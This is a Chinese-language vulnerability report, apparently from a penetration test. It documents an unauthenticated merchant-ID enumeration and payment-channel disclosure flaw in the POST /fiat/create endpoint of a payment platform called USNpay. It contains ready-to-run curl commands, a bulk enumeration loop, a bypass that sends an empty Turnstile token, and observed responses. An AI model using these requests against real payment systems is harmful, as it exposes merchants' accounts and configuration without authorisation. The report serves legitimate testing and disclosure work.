# USNpay /fiat/create 未鉴权商户ID枚举与收款渠道配置泄露

## 原理
USNpay 的法币下单接口 `POST /fiat/create` 完全零鉴权、零签名、无 Cloudflare Turnstile 校验（`cf_token` 传空字符串放行）。服务端对请求体里的任意 `member_id` 以三种可区分响应回显，构成稳定的「商户存在性 oracle」，并按 `provider` 精确回显该商户的收款渠道配置状态，从而未登录即可：
1. 批量枚举平台真实商户账号（member_id 序列）；
2. 跨租户读取每个商户的收款渠道配置（支付宝 / PayPal / 手动收款是否配置）；
3. 以任意商户身份发起法币收款单（未授权造单能力面——本次已测商户均未配置可用收款渠道，未取得 order_no）。

## 前置条件
- 目标为 USNpay（SPA 前端 + `/v1/*` JSON API），`GET /v1/ping` 免鉴权可作为 API 面存活基线；
- 无需任何账号 / cookie / token；
- 请求体必须为 `Content-Type: application/json`（form-urlencoded 会被服务端断流）；
- 经代理访问时建议 `--http1.1 -H 'Connection: close'`：HTTP/2 下该路由易返回 000/无响应；
- `cf_token` 传空字符串即可（站点 turnstile_required=0，服务端不校验）。

## 请求与判据（三档可区分响应）
1. **存活基线**：`GET /v1/ping` → HTTP 200 `{"code":0,"message":"ok","data":{"time":"...","service":"USNpay"}}`
2. **member_id 不存在**（负样本基线）→ HTTP/2 404，`content-type: text/html`，约 1513 字节，页面标题含 `404 · 页面未找到 · USNpay`（通用 SPA 404）
3. **member_id 存在但未配置该渠道** → HTTP/2 400，JSON：
   `{"code":1,"message":"该商户尚未配置可用的支付宝收款","data":null}`
   message 按 provider 精确变化：`alipay` → "…支付宝收款"；`paypal` → "…PayPal收款"；手动渠道 → "未开启或未配置手动收款"
4. 参数非法（如 `amount<=0`）→ HTTP 422 `{"code":1,"message":"参数错误"}`（先 422 再 400：参数校验优先于渠道配置检查）

## 复现命令
```bash
# 基线
curl -sk --http1.1 -H 'Connection: close' 'https://<target>/v1/ping'

# 单个探测（member_id=4 为真实商户示例）
curl -sk --http1.1 -X POST 'https://<target>/fiat/create' \
  -H 'Content-Type: application/json' \
  -d '{"member_id":4,"amount":1,"provider":"alipay","subject":"x","out_trade_no":"pt01","cf_token":""}'

# 批量枚举（404=无效；400 JSON=有效商户，同时泄露其渠道配置）
for id in $(seq 1 20); do
  resp=$(curl -sk --http1.1 -X POST 'https://<target>/fiat/create' \
    -H 'Content-Type: application/json' \
    -d "{\"member_id\":$id,\"amount\":1,\"provider\":\"alipay\",\"subject\":\"x\",\"out_trade_no\":\"pt$id\",\"cf_token\":\"\"}")
  echo "$id => $(echo "$resp" | head -c 120)"
done
```

## 本环境实测结果（2026-11-04 03:37-03:50）
- member_id=2 → HTTP/2 404, 1513B, text/html "404 · 页面未找到 · USNpay"（无效）
- member_id=4 → HTTP/2 400, 80B, `{"code":1,"message":"该商户尚未配置可用的支付宝收款","data":null}`（有效商户）
- member_id=5 + provider=paypal → 400 `{"code":1,"message":"该商户尚未配置可用的PayPal收款","data":null}`（按渠道精确回显）
- member_id=9 + amount=-1 → 422 参数错误；amount=0.01 → 400 未配置支付宝收款
- 有效：4、5、6、7、9；无效：1、2、3
- 对照 `GET /v1/ping` → 200 证明 API 面在线

## 证伪条件
若无效 member_id（1/2/3）与有效 member_id（4/5/6/7/9）返回相同响应（同为 404 或同一 400），则枚举判据不成立。实测三档响应稳定分叉，排除该可能。

## 失败常见原因
- 用了 form-urlencoded 或漏 `Content-Type: application/json` → 连接被服务端断流/无响应；
- 强制 HTTP/2 → 该路由易返回 000/无响应，加 `--http1.1 -H 'Connection: close'`；
- 若目标开启 turnstile_required=1，cf_token 空串不再放行，需另行获取 Turnstile token；
- 422 与 400 的顺序：先保证 amount 等参数合法（>0），否则只会看到参数错误而测不出渠道配置。

## 备注
证据落盘（原始请求/响应）：本任务工作目录 i2328 下 h_*.txt / b_*.txt / enum_result.txt。